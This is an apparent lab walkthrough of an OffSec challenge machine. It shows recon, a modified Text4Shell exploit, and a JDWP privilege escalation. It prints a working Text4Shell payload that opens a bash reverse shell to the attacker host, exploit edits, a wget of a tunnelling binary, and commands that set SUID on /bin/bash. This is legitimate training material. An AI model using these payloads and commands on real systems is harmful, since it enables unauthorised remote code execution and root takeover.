## Initial Foothold

Port scan `192.168.229.150`
```
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 61
8080/tcp open  http-proxy
|_http-favicon: Spring Java Framework
|_http-open-proxy: Proxy might be redirecting requests
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
|_http-title: Site doesn't have a title (text/plain;charset=UTF-8).
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 
|     Content-Type: text/plain;charset=UTF-8
|     Content-Length: 19
|     Date: Sun, 06 Dec 2026 05:15:20 GMT
|     Connection: close
|_    {"api-status":"up"}
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8080-TCP:V=7.991%I=7%D=12/6%Time=6B14EF68%P=x86_64-pc-linux-gnu%r(G
SF:etRequest,98,"HTTP/1\.1\x20200\x20\r\nContent-Type:\x20text/plain;chars
SF:et=UTF-8\r\nContent-Length:\x2019\r\nDate:\x20Sun,\x2006\x20Dec\x202026
SF:\x2005:15:20\x20GMT\r\nConnection:\x20close\r\n\r\n{\"api-status\":\"up
SF:\"}");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 8080(web) - nmap says its a proxy website. 
```
{"api-status":"up"}
```

Try using spose.py to see which ports are open over the proxy.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/Berlin]
└─$ python spose.py --proxy http://192.168.229.150:8080 --target 192.168.229.150
Scanning default common ports
Using proxy address http://192.168.229.150:8080
192.168.229.150:21 seems OPEN
192.168.229.150:22 seems OPEN
192.168.229.150:23 seems OPEN
192.168.229.150:25 seems OPEN
192.168.229.150:53 seems OPEN
192.168.229.150:69 seems OPEN
192.168.229.150:80 seems OPEN
192.168.229.150:109 seems OPEN
192.168.229.150:110 seems OPEN
192.168.229.150:123 seems OPEN
192.168.229.150:137 seems OPEN
192.168.229.150:138 seems OPEN
192.168.229.150:139 seems OPEN
192.168.229.150:143 seems OPEN
192.168.229.150:156 seems OPEN
192.168.229.150:389 seems OPEN
192.168.229.150:443 seems OPEN
192.168.229.150:546 seems OPEN
192.168.229.150:547 seems OPEN
192.168.229.150:995 seems OPEN
192.168.229.150:993 seems OPEN
192.168.229.150:2086 seems OPEN
192.168.229.150:2087 seems OPEN
192.168.229.150:2082 seems OPEN
192.168.229.150:2083 seems OPEN
192.168.229.150:3306 seems OPEN
192.168.229.150:8080 seems OPEN
192.168.229.150:8443 seems OPEN
192.168.229.150:10000 seems OPEN
```

So many ports, went to check some of them but nothing turned up. Tried gobuster.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/Berlin]
└─$ gobuster dir -u http://192.168.229.150:8080/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt  -k -t 30

===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.229.150:8080/
[+] Method:                  GET
[+] Threads:                 30
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
search               (Status: 200) [Size: 25]
error                (Status: 500) [Size: 105]
CHANGELOG            (Status: 200) [Size: 194]
Progress: 29999 / 29999 (100.00%)
===============================================================
Finished
===============================================================
```

On `/search`
```
{"query":"*","result":""}
```
On `/CHANGELOG`
```
# Changelog Version 0.2 - Added Apache Commons Text 1.8 Dependency for String Interpolation Version 0.1 - Initial beta version based on Spring Boot Framework - Added basic search functionality
```

Exploitdb for apache commons text 1.8 and we found Apache Commons Text 1.10.0 - 'Text4Shell' Remote Code Execution (RCE) 
https://www.exploit-db.com/exploits/52261

There are so many things to fix with this exploit. Comment out like 2 and line 13 as they are parts of the comments. Change line 43 which is the path to the path we found on `/search`. Change line 50 connection port to 8080 instead of 80. 
```
#original
path = f"/?data={encoded_payload}" # modify the parameter according to your target 
#edited
path = f"/search?query={encoded_payload}" # modify the parameter according to your target

#original
conn = http.client.HTTPConnection(target_ip, 80)
#edited
conn = http.client.HTTPConnection(target_ip, 8080)
```

Run the exploit like such. However we found out that request method for `POST` is not allowed.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/Berlin]
└─$ python3 52261.py 192.168.229.150 192.168.45.161 8080 
[!] Remember to modify the parameter according to your target
[+] Target: http://192.168.229.150/search?query=%24%7Bscript%3Ajavascript%3Avar%20p%3Djava.lang.Runtime.getRuntime%28%29.exec%28%5B%27bash%27%2C%27-c%27%2C%27bash%20-c%20%5C%27exec%20bash%20-i%20%3E%26%20/dev/tcp/192.168.45.161/8080%200%3E%261%5C%27%27%5D%29%7D
[+] Payload (decoded): ${script:javascript:var p=java.lang.Runtime.getRuntime().exec(['bash','-c','bash -c \'exec bash -i >& /dev/tcp/192.168.45.161/8080 0>&1\''])}
[+] Response Status: 405
{"timestamp":"2026-12-06T06:32:30.305+0000","status":405,"error":"Method Not Allowed","message":"Request method 'POST' not supported","path":"/search"}
```

We will edit the exploit at line 51 to do `GET` request instead. 
```
#original
conn.request("POST", path, body="", headers={
    "Host": target_ip,
    "Content-Type": "application/json",
    "Content-Length": "0"
})
#edited
conn.request("GET", path, body="", headers={
    "Host": target_ip,
#    "Content-Type": "application/json",
#    "Content-Length": "0"
})
```

Open penelope listener at port 8080. Run command below and obtain a reverse shell.
```
python3 52261.py 192.168.229.150 192.168.45.161 8080 
```

## Privesc
- `sudo -l` - cannot need password
- Check SUID -  nothing
- Check capabilities - nothing


Pretty sure this is the correct method. We see JDWP on linpeas and a local port 8000 that is open using it
```
root 698 0.0 1.7 2528964 34884 ? Ssl 04:28 0:00 java -Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y /opt/stats/App.java
```

We found an exploit on github targeting it. It is an RCE.
```bash
git clone https://github.com/IOActive/jdwp-shellifier
cd jdwp-shellifier
```

Start chisel and also send chisel to target machine. 
```
┌──(kali㉿kali)-[~/Documents/pivoting]
└─$ ./chisel64linux server -p 9999 --reverse
2026/12/06 02:27:05 server: Reverse tunnelling enabled
2026/12/06 02:27:05 server: Fingerprint v9wapIOFNp9sxenXWACPDOMzXROlFcJMYEa63A2ndwk=
2026/12/06 02:27:05 server: Listening on http://0.0.0.0:9999         
```

```
dev@lab-pwk2-student-cl5-150-ubuntu20-berlin-241-179:/tmp$ wget http://192.168.45.161/chisel64linux
--2026-12-06 07:53:00--  http://192.168.45.161/chisel64linux
Connecting to 192.168.45.161:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 8384512 (8.0M) [application/octet-stream]
Saving to: ‘chisel64linux’

chisel64linux                          100%[============================================================================>]   8.00M  2.25MB/s    in 3.5s    

2026-12-06 07:53:03 (2.27 MB/s) - ‘chisel64linux’ saved [8384512/8384512]

dev@lab-pwk2-student-cl5-150-ubuntu20-berlin-241-179:/tmp$ chmod +x chisel64linux 
dev@lab-pwk2-student-cl5-150-ubuntu20-berlin-241-179:/tmp$ ./chisel64linux client KALI_IP:9999 R:socks R:8000:127.0.0.1:8000
^Z
[1]+  Stopped                 ./chisel64linux client KALI_IP:9999 R:socks R:8000:127.0.0.1:8000
dev@lab-pwk2-student-cl5-150-ubuntu20-berlin-241-179:/tmp$ bg
[1]+ ./chisel64linux client KALI_IP:9999 R:socks R:8000:127.0.0.1:8000 &
```

```
#On kali
python2 jdwp-shellifier.py -t 127.0.0.1 -p 8000 --cmd 'id'
python2 jdwp-shellifier.py -t 127.0.0.1 -p 8000 --cmd 'chmod u+s /bin/bash'
```

Afterwards run bash -p.
However I broke the machine and just ran dirtyfrag.